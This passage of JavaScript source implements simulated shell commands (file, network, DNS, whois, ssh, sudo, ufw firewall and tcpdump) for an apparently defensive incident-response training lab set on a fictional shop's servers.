  return fn({ sh, m: sh.machine, user: who(sh, asRoot), args, stdin, quiet, asRoot });
}

const COMMANDS = {
  help: () => result(HELP),
  man({ args }) {
    if (!args[0]) return fail('What manual page do you want?\nFor example, try man grep');
    if (!MAN[args[0]]) return fail(`No manual entry for ${args[0]}`);
    return result(`${args[0]}: ${MAN[args[0]]}\n`);
  },
  clear: () => result('', '', 0, { clear: true }),
  history({ sh }) {
    return result(sh.history.map((c, i) => `${String(i + 1).padStart(5)}  ${c}`).join('\n') + '\n');
  },
  whoami: ({ user }) => result(user.name + '\n'),
  groups: ({ user }) => result(user.groups.join(' ') + '\n'),
  id({ sh, user, args }) {
    const name = args.find((a) => !a.startsWith('-'));
    if (name && name !== user.name) {
      const row = (sh.host === 'web01' ? PASSWD_WEB01 : PASSWD_LAB).split('\n').find((l) => l.startsWith(name + ':'));
      if (!row) return fail(`id: '${name}': no such user`);
      const [, , uid, gid] = row.split(':');
      const groups = (sh.host === 'web01' ? GROUP_WEB01 : 'root:x:0:\nanalyst:x:1000:\n').split('\n').filter(Boolean).map((l) => l.split(':'));
      const primary = (groups.find((g) => g[2] === gid) || [name])[0];
      const extra = groups.filter((g) => g[2] !== gid && (g[3] || '').split(',').includes(name)).map((g) => `${g[2]}(${g[0]})`);
      return result(`uid=${uid}(${name}) gid=${gid}(${primary}) groups=${[`${gid}(${primary})`, ...extra].join(',')}\n`);
    }
    if (user.root) return result('uid=0(root) gid=0(root) groups=0(root)\n');
    const h = HOSTS[sh.host];
    const extra = h.groups.includes('adm') ? ',4(adm)' : '';
    return result(`uid=${h.uid}(analyst) gid=${h.uid}(analyst) groups=${h.uid}(analyst)${extra}\n`);
  },
  hostname({ sh, args }) {
    const h = HOSTS[sh.host];
    if (args[0] === '-I') return result(h.ip + ' \n');
    return result(h.name + '\n');
  },
  uname({ sh, args }) {
    const h = HOSTS[sh.host];
    if (args.includes('-a')) return result(`Linux ${h.name} 5.15.0-97-generic #107-Ubuntu SMP Wed Feb 7 13:26:48 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux\n`);
    if (args.includes('-r')) return result('5.15.0-97-generic\n');
    return result('Linux\n');
  },
  date: () => result(NOW + '\n'),
  pwd: ({ m }) => result(m.cwd + '\n'),
  echo({ args }) {
    let a = args;
    let nl = true;
    if (a[0] === '-n') {
      nl = false;
      a = a.slice(1);
    }
    if (a[0] === '-e') a = a.slice(1).map((s) => s.replace(/\\n/g, '\n').replace(/\\t/g, '\t'));
    return result(a.join(' ') + (nl ? '\n' : ''));
  },
  cd({ m, args, user }) {
    const target = args[0] === undefined || args[0] === '~' ? '/home/analyst' : args[0] === '-' ? m.prev : args[0];
    const path = resolvePath(m, target);
    const node = m.fs[path];
    if (!node) return fail(`bash: cd: ${args[0]}: No such file or directory`);
    if (!node.d) return fail(`bash: cd: ${args[0]}: Not a directory`);
    if (!canEnter(m, path, user) || !allowed(node, user, X)) return fail(`bash: cd: ${args[0]}: Permission denied`);
    m.prev = m.cwd;
    m.cwd = path;
    return result();
  },
  ls({ m, args, user }) {
    const { flags, rest, bad } = parseFlags(args, 'laAhdR1t');
    if (bad) return unsupported(`ls ${bad} is not available here. Try ls, ls -l, ls -a or ls -la.`);
    const targets = rest.length ? rest : ['.'];
    const files = [];
    const dirs = [];
    const errs = [];
    for (const t of targets) {
      const path = resolvePath(m, t);
      const node = m.fs[path];
      if (!node) {
        errs.push(`ls: cannot access '${t}': No such file or directory`);
        continue;
      }
      if (!node.d || flags.has('d')) {
        if (!canEnter(m, path, user)) errs.push(`ls: cannot access '${t}': Permission denied`);
        else files.push([t, node]);
        continue;
      }
      if (!canEnter(m, path, user) || !allowed(node, user, R)) {
        errs.push(`ls: cannot open directory '${t}': Permission denied`);
        continue;
      }
      let names = children(m.fs, path);
      if (!flags.has('a') && !flags.has('A')) names = names.filter((n) => !n.startsWith('.'));
      let entries = names.map((n) => [n, m.fs[(path === '/' ? '' : path) + '/' + n]]);
      if (flags.has('a')) entries = [['.', node], ['..', m.fs[resolvePath(m, path + '/..')] || node], ...entries];
      let body;
      if (flags.has('l')) body = `total ${entries.length * 4}\n` + longList(entries);
      else body = entries.map((e) => e[0]).join(flags.has('1') ? '\n' : '  ');
      dirs.push([t, body]);
    }
    // Like the real ls: file arguments first, listed together and sorted, then each folder.
    const byName = (a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : 0);
    files.sort(byName);
    dirs.sort(byName);
    const blocks = [];
    if (files.length) blocks.push(flags.has('l') ? longList(files) : files.map((f) => f[0]).join(flags.has('1') ? '\n' : '  '));
    for (const [t, body] of dirs) blocks.push(targets.length > 1 ? (body ? `${t}:\n${body}` : `${t}:`) : body);
    const out = blocks.filter((b) => b !== '').join('\n\n');
    return result(out ? out + '\n' : '', errs.length ? errs.join('\n') + '\n' : '', errs.length ? 2 : 0);
  },
  cat({ m, args, user, stdin }) {
    const { rest, bad, flags } = parseFlags(args, 'n');
    if (bad) return unsupported(`cat ${bad} is not available here.`);
    if (!rest.length) return result(stdin || '');
    let out = '';
    const errs = [];
    for (const f of rest) {
      const r = readFile(m, f, user, 'cat');
      if (r.err) errs.push(r.err);
      else out += r.text;
    }
    if (flags.has('n')) out = out.split('\n').map((l, i, a) => (i === a.length - 1 && !l ? '' : `${String(i + 1).padStart(6)}\t${l}`)).join('\n');
    return result(out, errs.length ? errs.join('\n') + '\n' : '', errs.length ? 1 : 0);
  },
  head: (c) => headTail(c, 'head'),
  tail: (c) => headTail(c, 'tail'),
  file({ m, args, user }) {
    if (!args.length) return fail('Usage: file FILE');
    const lines = args.map((f) => {
      const path = resolvePath(m, f);
      const node = m.fs[path];
      if (!node) return `${f}: cannot open \`${f}' (No such file or directory)`;
      if (node.d) return `${f}: directory`;
      if (node.text === undefined) return `${f}: ELF 64-bit LSB pie executable, x86-64, dynamically linked`;
      if (!allowed(node, user, R)) return `${f}: regular file, no read permission`;
      if (node.text.startsWith('#!/bin/bash')) return `${f}: Bourne-Again shell script, ASCII text executable`;
      if (f.endsWith('.bin')) return `${f}: data`;
      if (f.endsWith('.json')) return `${f}: JSON text data`;
      if (f.endsWith('.csv')) return `${f}: CSV text`;
      if (node.text.startsWith('<!doctype html')) return `${f}: HTML document, ASCII text`;
      return `${f}: ASCII text`;
    });
    return result(lines.join('\n') + '\n');
  },
  find: findCmd,
  chmod({ m, args, user }) {
    if (args.length < 2) return fail("chmod: missing operand\nTry 'chmod --help' for more information.");
    const [modeArg, ...files] = args;
    const errs = [];
    for (const f of files) {
      const path = resolvePath(m, f);
      const node = m.fs[path];
      if (!node) {
        errs.push(`chmod: cannot access '${f}': No such file or directory`);
        continue;
      }
      if (!user.root && node.user !== user.name) {
        errs.push(`chmod: changing permissions of '${f}': Operation not permitted`);
        continue;
      }
      const next = applyMode(node.mode, modeArg);
      if (next === null) return unsupported(`chmod could not understand "${modeArg}". Use numbers such as 640, or letters such as o-r or u+x.`);
      node.mode = next;
    }
    return result('', errs.length ? errs.join('\n') + '\n' : '', errs.length ? 1 : 0);
  },
  chown({ args, user, m }) {
    if (args.length < 2) return fail('chown: missing operand');
    if (!user.root) return fail(`chown: changing ownership of '${args[args.length - 1]}': Operation not permitted`);
    const [owner, ...files] = args;
    for (const f of files) {
      const node = m.fs[resolvePath(m, f)];
      if (node) node.user = owner.split(':')[0];
    }
    return result();
  },
  sha256sum({ m, args, user, stdin }) {
    if (args[0] === '-c') {
      const r = readFile(m, args[1] || '', user, 'sha256sum');
      if (r.err) return fail(r.err);
      const lines = r.text.split('\n').filter(Boolean);
      let out = '';
      let failed = 0;
      for (const line of lines) {
        const mm = /^([0-9a-f]{64})\s+\*?(.+)$/.exec(line.trim());
        if (!mm) continue;
        const base = args[1].includes('/') ? args[1].slice(0, args[1].lastIndexOf('/') + 1) : '';
        const f = readFile(m, base + mm[2], user, 'sha256sum');
        const ok = !f.err && sha256Hex(f.text) === mm[1];
        if (!ok) failed++;
        out += `${mm[2]}: ${ok ? 'OK' : 'FAILED'}\n`;
      }
      return result(out, failed ? `sha256sum: WARNING: ${failed} computed checksum did NOT match\n` : '', failed ? 1 : 0);
    }
    if (!args.length) return result(`${sha256Hex(stdin || '')}  -\n`);
    let out = '';
    const errs = [];
    for (const f of args) {
      const r = readFile(m, f, user, 'sha256sum');
      if (r.err) errs.push(r.err);
      else out += `${sha256Hex(r.text)}  ${f}\n`;
    }
    return result(out, errs.length ? errs.join('\n') + '\n' : '', errs.length ? 1 : 0);
  },
  base64({ m, args, user, stdin }) {
    const decode = args.includes('-d') || args.includes('--decode');
    const files = args.filter((a) => !a.startsWith('-'));
    let input = stdin || '';
    if (files.length) {
      const r = readFile(m, files[0], user, 'base64');
      if (r.err) return fail(r.err);
      input = r.text;
    }
    if (decode) {
      try {
        return result(fromBase64(input.replace(/\s+/g, '')));
      } catch {
        return fail('base64: invalid input');
      }
    }
    const enc = toBase64(input);
    return result((enc.match(/.{1,76}/g) || ['']).join('\n') + '\n');
  },
  grep: grepCmd,
  wc({ m, args, user, stdin }) {
    const { flags, rest, bad } = parseFlags(args, 'lwc');
    if (bad) return unsupported(`wc ${bad} is not available here. Try wc -l.`);
    const count = (t) => [(t.match(/\n/g) || []).length, (t.match(/\S+/g) || []).length, utf8(t).length];
    const pick = (c) => (flags.size ? [flags.has('l') && c[0], flags.has('w') && c[1], flags.has('c') && c[2]].filter((x) => x !== false) : c);
    if (!rest.length) return result(pick(count(stdin || '')).join(' ') + '\n');
    const rows = [];
    const total = [0, 0, 0];
    for (const f of rest) {
      const r = readFile(m, f, user, 'wc');
      if (r.err) return fail(r.err);
      const c = count(r.text);
      c.forEach((v, k) => (total[k] += v));
      rows.push([pick(c), f]);
    }
    if (rows.length === 1) return result(rows[0][0].join(' ') + ' ' + rows[0][1] + '\n');
    rows.push([pick(total), 'total']);
    const width = Math.max(...rows.flatMap((r) => r[0].map((v) => String(v).length)));
    return result(rows.map((r) => r[0].map((v) => String(v).padStart(width)).join(' ') + ' ' + r[1]).join('\n') + '\n');
  },
  sort({ m, args, user, stdin }) {
    const { flags, rest, bad } = parseFlags(args, 'nru');
    if (bad) return unsupported(`sort ${bad} is not available here. Try sort, sort -n, sort -r or sort -u.`);
    let text = stdin || '';
    if (rest.length) {
      const r = readFile(m, rest[0], user, 'sort');
      if (r.err) return fail(r.err);
      text = r.text;
    }
    let lines = text.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    if (flags.has('n')) lines.sort((a, b) => (parseFloat(a) || 0) - (parseFloat(b) || 0) || (a < b ? -1 : a > b ? 1 : 0));
    else lines.sort((a, b) => (a < b ? -1 : a > b ? 1 : 0));
    if (flags.has('r')) lines.reverse();
    if (flags.has('u')) lines = lines.filter((l, i) => i === 0 || l !== lines[i - 1]);
    return result(lines.length ? lines.join('\n') + '\n' : '');
  },
  uniq({ m, args, user, stdin }) {
    const { flags, rest, bad } = parseFlags(args, 'c');
    if (bad) return unsupported(`uniq ${bad} is not available here. Try uniq or uniq -c.`);
    let text = stdin || '';
    if (rest.length) {
      const r = readFile(m, rest[0], user, 'uniq');
      if (r.err) return fail(r.err);
      text = r.text;
    }
    const lines = text.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    const out = [];
    for (const l of lines) {
      if (out.length && out[out.length - 1].line === l) out[out.length - 1].n++;
      else out.push({ line: l, n: 1 });
    }
    return result(out.map((o) => (flags.has('c') ? `${String(o.n).padStart(7)} ${o.line}` : o.line)).join('\n') + (out.length ? '\n' : ''));
  },
  cut({ m, args, user, stdin }) {
    let delim = '\t';
    let fields = null;
    const files = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i];
      if (a === '-d') delim = args[++i] ?? '';
      else if (a.startsWith('-d')) delim = a.slice(2);
      else if (a === '-f') fields = args[++i];
      else if (a.startsWith('-f')) fields = a.slice(2);
      else if (a.startsWith('-')) return unsupported(`cut ${a} is not available here. Use cut -d, -f2 file.`);
      else files.push(a);
    }
    if (!fields) return fail('cut: you must specify a list of fields with -f');
    const wanted = new Set();
    for (const part of fields.split(',')) {
      const [a, b] = part.split('-').map((x) => (x === '' ? null : Number(x)));
      if (part.includes('-')) for (let k = a || 1; k <= (b || 50); k++) wanted.add(k);
      else wanted.add(a);
    }
    let text = stdin || '';
    if (files.length) {
      const r = readFile(m, files[0], user, 'cut');
      if (r.err) return fail(r.err);
      text = r.text;
    }
    const lines = text.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    return result(lines.map((l) => (l.includes(delim) ? l.split(delim).filter((_, k) => wanted.has(k + 1)).join(delim) : l)).join('\n') + (lines.length ? '\n' : ''));
  },
  awk({ m, args, user, stdin }) {
    let sep = null;
    let prog = null;
    const files = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i];
      if (a === '-F') sep = args[++i];
      else if (a.startsWith('-F')) sep = a.slice(2);
      else if (prog === null) prog = a;
      else files.push(a);
    }
    const mm = /^\s*(?:NR\s*>\s*(\d+)\s*)?\{\s*print\s*(.*?)\s*;?\s*\}\s*$/.exec(prog || '');
    if (!mm) return unsupported("this lab's awk understands programs like '{print $1}', '{print $1, $3}' and 'NR>1 {print $2}'.");
    const skip = mm[1] ? Number(mm[1]) : 0;
    const items = mm[2] ? mm[2].split(/\s*,\s*/) : ['$0'];
    if (!items.every((x) => /^\$(\d+|NF)$/.test(x))) return unsupported("this lab's awk can print fields such as $1, $2 or $NF.");
    let text = stdin || '';
    if (files.length) {
      const r = readFile(m, files[0], user, 'awk');
      if (r.err) return fail(r.err.replace(/^awk: /, 'awk: cannot open '));
      text = r.text;
    }
    const lines = text.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    const out = [];
    lines.forEach((l, i) => {
      if (i + 1 <= skip) return;
      const f = sep ? l.split(sep) : l.trim().split(/\s+/);
      out.push(items.map((x) => (x === '$0' ? l : x === '$NF' ? f[f.length - 1] : f[Number(x.slice(1)) - 1] ?? '')).join(' '));
    });
    return result(out.length ? out.join('\n') + '\n' : '');
  },
  ps({ sh, args }) {
    const rows = PROCESSES[sh.host].map((r) => (r[10] === 'ps aux' ? [...r.slice(0, 10), ['ps', ...args].join(' '), r[11]] : r));
    if (!args.length) return result('    PID TTY          TIME CMD\n   1502 pts/0    00:00:00 bash\n   1530 pts/0    00:00:00 ps\n');
    if (args.includes('-ef')) {
      const clock = (t) => { const [mm, ss] = t.split(':'); return `00:${mm.padStart(2, '0')}:${ss}`; };
      const lines = rows.map((r) => `${r[0].padEnd(8)} ${String(r[1]).padStart(5)} ${String(r[11]).padStart(5)}  0 ${r[8]} ${r[6].padEnd(8)} ${clock(r[9])} ${r[10]}`);
      return result('UID        PID  PPID  C STIME TTY          TIME CMD\n' + lines.join('\n') + '\n');
    }
    const lines = rows.map((r) => `${r[0].padEnd(8)} ${String(r[1]).padStart(5)} ${r[2].padStart(4)} ${r[3].padStart(4)} ${String(r[4]).padStart(7)} ${String(r[5]).padStart(6)} ${r[6].padEnd(8)} ${r[7].padEnd(4)} ${r[8]} ${r[9].padStart(6)} ${r[10]}`);
    return result('USER       PID %CPU %MEM     VSZ    RSS TTY      STAT START   TIME COMMAND\n' + lines.join('\n') + '\n');
  },
  ss: ssCmd,
  netstat: ssCmd,
  ip({ sh, args }) {
    const h = HOSTS[sh.host];
    const sub = args[0] || 'addr';
    if (['a', 'addr', 'address'].includes(sub)) {
      return result(`1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP
    link/ether ${h.mac} brd ff:ff:ff:ff:ff:ff
    inet ${h.ip}/24 brd 10.10.0.255 scope global eth0
`);
    }
    if (['r', 'route'].includes(sub)) {
      if (sh.host === 'lab') return result(`default via 10.10.0.1 dev eth0 proto dhcp src ${h.ip} metric 100\n10.10.0.0/24 dev eth0 proto kernel scope link src ${h.ip} metric 100\n`);
      return result(`default via 10.10.0.1 dev eth0 proto static\n10.10.0.0/24 dev eth0 proto kernel scope link src ${h.ip}\n`);
    }
    if (['n', 'neigh', 'neighbour', 'neighbor'].includes(sub)) {
      const neigh = {
        lab: ['10.10.0.1 dev eth0 lladdr 02:42:0a:0a:00:01 REACHABLE', '10.10.0.21 dev eth0 lladdr 02:42:0a:0a:00:15 REACHABLE', '10.10.0.31 dev eth0 lladdr 02:42:0a:0a:00:1f STALE'],
        web01: ['10.10.0.1 dev eth0 lladdr 02:42:0a:0a:00:01 REACHABLE', '10.10.0.5 dev eth0 lladdr 02:42:0a:0a:00:05 REACHABLE', '10.10.0.9 dev eth0 lladdr 3c:22:fb:91:4e:07 REACHABLE', '10.10.0.31 dev eth0 lladdr 02:42:0a:0a:00:1f REACHABLE', '10.10.0.7 dev eth0 lladdr 8c:85:90:1a:2b:3c STALE'],
      };
      return result(neigh[sh.host].join('\n') + '\n');
    }
    return unsupported('this lab knows ip addr, ip route and ip neigh.');
  },
  ifconfig({ sh }) {
    const h = HOSTS[sh.host];
    return result(`eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet ${h.ip}  netmask 255.255.255.0  broadcast 10.10.0.255
        ether ${h.mac}  txqueuelen 1000  (Ethernet)

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
`);
  },
  ping: pingCmd,
  traceroute({ sh, args }) {
    const target = args.find((a) => !a.startsWith('-'));
    if (!target) return fail('Usage: traceroute HOST');
    const t = lookupTarget(sh, target, 'traceroute');
    if (t.error) return fail(t.error);
    if (t.block) return t.block;
    return result(`traceroute to ${target} (${t.ip}), 30 hops max, 60 byte packets\n 1  ${NAME_OF[t.ip] || t.ip} (${t.ip})  0.412 ms  0.398 ms  0.405 ms\n`);
  },
  dig: digCmd,
  nslookup({ args }) {
    let type = 'A';
    const names = [];
    for (const a of args) {
      const t = /^-(?:type|query|q)=(\w+)$/i.exec(a);
      if (t) type = t[1].toUpperCase();
      else if (a.startsWith('-')) return unsupported(`nslookup ${a} is not available here. Try nslookup NAME or nslookup -type=MX NAME (also NS, TXT).`);
      else names.push(a);
    }
    const name = names[0];
    if (!name) return fail('Usage: nslookup [-type=MX|NS|TXT] NAME');
    const head = 'Server:\t\t10.10.0.1\nAddress:\t10.10.0.1#53\n\n';
    if (/^\d+\.\d+\.\d+\.\d+$/.test(name)) {
      const arpa = name.split('.').reverse().join('.') + '.in-addr.arpa';
      if (!PTR[name]) return result(head + `** server can't find ${arpa}: NXDOMAIN\n`, '', 1);
      return result(head + `${arpa}\tname = ${PTR[name]}\n`);
    }
    const clean = name.replace(/\.$/, '');
    const rec = DNS[clean];
    if (!rec) return result(head + `** server can't find ${clean}: NXDOMAIN\n`, '', 1);
    const nonAuth = clean.endsWith('.internal') || !clean.includes('.') ? '' : 'Non-authoritative answer:\n';
    const answers = rec[type] || [];
    if (!answers.length) return result(head + nonAuth + `*** Can't find ${clean}: No answer\n`);
    const show = {
      A: (v) => `Name:\t${clean}\nAddress: ${v}`,
      MX: (v) => `${clean}\tmail exchanger = ${v}`,
      NS: (v) => `${clean}\tnameserver = ${v}`,
      TXT: (v) => `${clean}\ttext = ${v}`,
    }[type];
    if (!show) return unsupported(`nslookup -type=${type} is not available here. Try A, MX, NS or TXT.`);
    return result(head + nonAuth + answers.map(show).join('\n') + '\n');
  },
  host({ args }) {
    const t = args.indexOf('-t');
    const type = t >= 0 ? (args[t + 1] || 'A').toUpperCase() : null;
    const name = args.filter((a, i) => !a.startsWith('-') && (t < 0 || i !== t + 1))[0];
    if (!name) return fail('Usage: host NAME');
    const rec = DNS[name.replace(/\.$/, '')];
    if (!rec) return result(`Host ${name} not found: 3(NXDOMAIN)\n`, '', 1);
    const out = [];
    if ((!type || type === 'A') && rec.A) out.push(...rec.A.map((ip) => `${name} has address ${ip}`));
    if ((!type || type === 'MX') && rec.MX) out.push(...rec.MX.map((mx) => `${name} mail is handled by ${mx}`));
    if (type === 'TXT' && rec.TXT) out.push(...rec.TXT.map((x) => `${name} descriptive text ${x}`));
    if (type === 'NS' && rec.NS) out.push(...rec.NS.map((x) => `${name} name server ${x}`));
    if (!out.length) out.push(`${name} has no ${type || 'A'} record`);
    return result(out.join('\n') + '\n');
  },
  whois({ args }) {
    const q = args[0];
    if (!q) return fail('Usage: whois DOMAIN-OR-ADDRESS');
    if (/^(www\.)?tundemart\.example$/.test(q)) {
      return result(`Domain Name: tundemart.example
Registrar: Example Registrar Ltd
Creation Date: 2019-07-14
Registry Expiry Date: 2027-07-14
Registrant Organization: TundeMart Ltd
Registrant Country: NG
Registrant Email: Redacted for privacy
Name Server: ns1.dnshost.example
Name Server: ns2.dnshost.example
`);
    }
    if (q === 'tundemart-staff-login.example') {
      return result(`Domain Name: tundemart-staff-login.example
Registrar: Cheap Names Online
Creation Date: 2026-03-09
Registry Expiry Date: 2027-03-09
Registrant Organization: Redacted for privacy
Registrant Country: Redacted for privacy
Name Server: ns1.cheap-names.example
Name Server: ns2.cheap-names.example
`);
    }
    if (/^(203\.0\.113|198\.51\.100|192\.0\.2)\.\d+$/.test(q)) {
      return result(`NetRange:  ${q.split('.').slice(0, 3).join('.')}.0 - ${q.split('.').slice(0, 3).join('.')}.255
NetName:   DOCUMENTATION-RANGE
Comment:   This range is reserved for examples and training (RFC 5737).
Comment:   In a real investigation you would see the internet provider that owns the address.
`);
    }
    if (/^10\./.test(q)) return result(`NetRange:  10.0.0.0 - 10.255.255.255\nNetName:   PRIVATE-ADDRESS-ABLK-RFC1918-IANA-RESERVED\nComment:   Private network address: it belongs to whoever runs the local network.\n`);
    return fail(`No match for "${q}".`);
  },
  curl: curlCmd,
  openssl: opensslCmd,
  nmap: nmapCmd,
  ssh({ sh, args }) {
    const target = args.find((a) => !a.startsWith('-'));
    if (!target) return fail('usage: ssh [user@]hostname');
    const host = target.includes('@') ? target.split('@')[1] : target;
    const t = lookupTarget(sh, host, 'ssh');
    if (t.error) return fail(t.error);
    if (t.block) return t.block;
    if (t.ip === HOSTS[sh.host].ip) return fail(`${NOTE}you are already on ${HOSTS[sh.host].name}.`);
    const user = target.includes('@') ? target.split('@')[0] : 'analyst';
    if (t.ip !== '10.10.0.21') return fail(`${user}@${host}: Permission denied (publickey).`, 255);
    if (user !== 'analyst') {
      return fail(`${user}@${host}: Permission denied (publickey,password).\n${NOTE}only your own account, analyst, has a key on this server. Logging in as anyone else needs their permission in writing.`, 255);
    }
    sh.stack.push('web01');
    return result(`Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-97-generic x86_64)
Last login: Thu Mar 12 09:10:11 2026 from 10.10.0.5
${NOTE}you are now on web01, the shop's web server. Type exit to go back.
`);
  },
  exit({ sh }) {
    if (sh.stack.length > 1) {
      sh.stack.pop();
      return result('logout\nConnection to shop.tundemart.internal closed.\n');
    }
    return result(NOTE + 'this is the machine you started on, so there is nowhere to exit to.\n');
  },
  logout: (c) => COMMANDS.exit(c),
  sudo({ sh, args, stdin, quiet }) {
    const h = HOSTS[sh.host];
    if (!args.length) return fail('usage: sudo -l | sudo command');
    if (args[0] === '-l') {
      if (!h.sudo.length) return fail(`Sorry, user analyst may not run sudo on ${h.name}.`);
      return result(`Matching Defaults entries for analyst on ${h.name}:
    env_reset, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User analyst may run the following commands on ${h.name}:
    (root) NOPASSWD: /usr/sbin/ufw
    (root) NOPASSWD: /usr/bin/tcpdump
    (root) NOPASSWD: /usr/bin/systemctl status *
`);
    }
    if (!h.sudo.length) return fail(`analyst is not in the sudoers file.  This incident will be reported.`);
    const cmd = args[0];
    const okSystemctl = cmd === 'systemctl' && args[1] === 'status';
    if (!h.sudo.includes(cmd) || (cmd === 'systemctl' && !okSystemctl)) {
      const path = { cat: '/usr/bin/cat', ls: '/usr/bin/ls', bash: '/usr/bin/bash', su: '/usr/bin/su', chmod: '/usr/bin/chmod' }[cmd] || '/usr/bin/' + cmd;
      return fail(`Sorry, user analyst is not allowed to execute '${path}${args.length > 1 ? ' ' + args.slice(1).join(' ') : ''}' as root on ${h.name}.`);
    }
    return runCommand(sh, args, stdin, quiet, true);
  },
  ufw({ m, args, asRoot }) {
    if (!asRoot) return fail('ERROR: You need to be root to run this script');
    const sub = args[0];
    const VERBS = { allow: 'ALLOW', deny: 'DENY', limit: 'LIMIT' };
    if (!m.ufwDefaults) m.ufwDefaults = { incoming: 'deny', outgoing: 'allow', routed: 'disabled' };
    if (sub === 'status') {
      const mode = args[1];
      if (mode && mode !== 'verbose' && mode !== 'numbered') return unsupported('this lab understands ufw status, ufw status verbose and ufw status numbered.');
      const d = m.ufwDefaults;
      const head = mode === 'verbose' ? `Status: active\nLogging: on (low)\nDefault: ${d.incoming} (incoming), ${d.outgoing} (outgoing), ${d.routed} (routed)\nNew profiles: skip\n\n` : 'Status: active\n\n';
      const pad = mode === 'numbered' ? '     ' : '';
      const rows = m.ufw.map((r, i) => `${mode === 'numbered' ? `[${String(i + 1).padStart(2)}] ` : ''}${r.to.padEnd(27)}${r.action.padEnd(12)}${r.from}`);
      return result(head + `${pad}To                         Action      From\n${pad}--                         ------      ----\n` + rows.join('\n') + '\n');
    }
    if (sub === 'default') {
      const policy = args[1];
      const dir = args[2] || 'incoming';
      if (!['allow', 'deny', 'reject'].includes(policy) || !['incoming', 'outgoing'].includes(dir) || args.length > 3) return unsupported('this lab understands ufw default deny incoming and ufw default deny outgoing (or allow).');
      m.ufwDefaults[dir] = policy;
      return result(`Default ${dir} policy changed to '${policy}'\n(be sure to update your rules accordingly)\n`);
    }
    let position = 0;
    let words = args;
    if (sub === 'insert') {
      position = Number(args[1]);
      if (!/^\d+$/.test(args[1] || '') || position < 1 || position > m.ufw.length) return fail(`ERROR: Invalid position '${args[1] || ''}'`);
      words = args.slice(2);
      if (!VERBS[words[0]]) return unsupported('use insert with a rule, for example: sudo ufw insert 1 deny from 203.0.113.52');
    }
    if (VERBS[words[0]]) {
      const rule = parseUfwRule(words.slice(1));
      if (!rule) return unsupported('this lab understands rules such as: sudo ufw deny 3306/tcp, sudo ufw limit 22/tcp, sudo ufw deny from 203.0.113.52, sudo ufw allow from 10.10.0.0/24 to any port 22 proto tcp, or sudo ufw allow out to 10.10.0.1 port 53.');
      const action = `${VERBS[words[0]]} ${rule.dir}`;
      const existing = m.ufw.find((r) => r.to === rule.to && r.from === rule.from && r.action.endsWith(rule.dir));
      if (existing) {
        if (existing.action === action) return result(position ? 'Skipping inserting existing rule\n' : 'Skipping adding existing rule\n');
        existing.action = action;
        return result('Rule updated\n');
      }
      const entry = { to: rule.to, from: rule.from, action };
      if (position) {
        m.ufw.splice(position - 1, 0, entry);
        return result('Rule inserted\n');
      }
      m.ufw.push(entry);
      return result('Rule added\n');
    }
    if (sub === 'delete') {
      const verb = args[1];
      const rule = parseUfwRule(args.slice(2));
      if (!rule || !VERBS[verb]) return unsupported('use the same words as the rule, for example: sudo ufw delete allow 8080/tcp');
      const i = m.ufw.findIndex((r) => r.to === rule.to && r.from === rule.from && r.action === `${VERBS[verb]} ${rule.dir}`);
      if (i < 0) return result('Could not delete non-existent rule\n');
      m.ufw.splice(i, 1);
      return result('Rule deleted\n');
    }
    return unsupported('this lab understands ufw status, ufw default, ufw allow, ufw deny, ufw limit, ufw insert and ufw delete.');
  },
  tcpdump({ asRoot, args }) {
    if (!asRoot) return fail('tcpdump: eth0: You don\'t have permission to capture on that device\n(socket: Operation not permitted)');
    const c = args.indexOf('-c');
    const n = c >= 0 ? Math.max(1, Math.min(PACKETS.length, Number(args[c + 1]) || PACKETS.length)) : PACKETS.length;
    const head = 'tcpdump: verbose output suppressed, use -v[v]... for full protocol decode\nlistening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes\n';
    return result(head + PACKETS.slice(0, n).join('\n') + `\n${n} packets captured\n`);
  },
  systemctl({ sh, args }) {
    const services = SERVICES[sh.host];
    if (args[0] === 'status') {
      const name = (args[1] || '').replace(/\.service$/, '');
      const s = services.find((x) => x.name === name);
      if (!s) return fail(`Unit ${name}.service could not be found.`, 4);
      return result(`● ${s.name}.service - ${s.desc}
     Loaded: loaded (/lib/systemd/system/${s.name}.service; enabled; vendor preset: enabled)
     Active: active (running) since Thu 2026-03-12 08:00:11 WAT; 1h 15min ago
   Main PID: ${s.pid} (${s.proc})
`);
    }
    if (args[0] === 'list-units' || !args.length) {
      const rows = services.map((s) => `  ${(s.name + '.service').padEnd(16)} loaded active running ${s.desc}`);
      return result(`  UNIT             LOAD   ACTIVE SUB     DESCRIPTION\n${rows.join('\n')}\n\n${services.length} loaded units listed.\n`);
    }
    if (['start', 'stop', 'restart', 'enable', 'disable'].includes(args[0])) return fail('Failed to ' + args[0] + ' ' + (args[1] || '') + ': Access denied\nSee system logs and \'systemctl status\' for details.');
    return unsupported('this lab knows systemctl status NAME and systemctl list-units --type=service.');
  },
  last({ sh }) {
    if (sh.host !== 'web01') return result('analyst  pts/0        10.10.0.7        Thu Mar 12 09:00   still logged in\n\nwtmp begins Mon Mar  2 08:00:01 2026\n');
    return result(`analyst  pts/0        10.10.0.5        Thu Mar 12 09:10   still logged in
emeka    pts/1        198.51.100.77    Thu Mar 12 09:05   still logged in
chidi    pts/0        10.10.0.7        Thu Mar 12 08:58 - 09:01  (00:03)
chidi    pts/0        10.10.0.7        Wed Mar 11 17:20 - 18:02  (00:42)

wtmp begins Mon Mar  2 08:00:01 2026
`);
  },
  w({ sh }) {
    const rows = sh.host === 'web01'
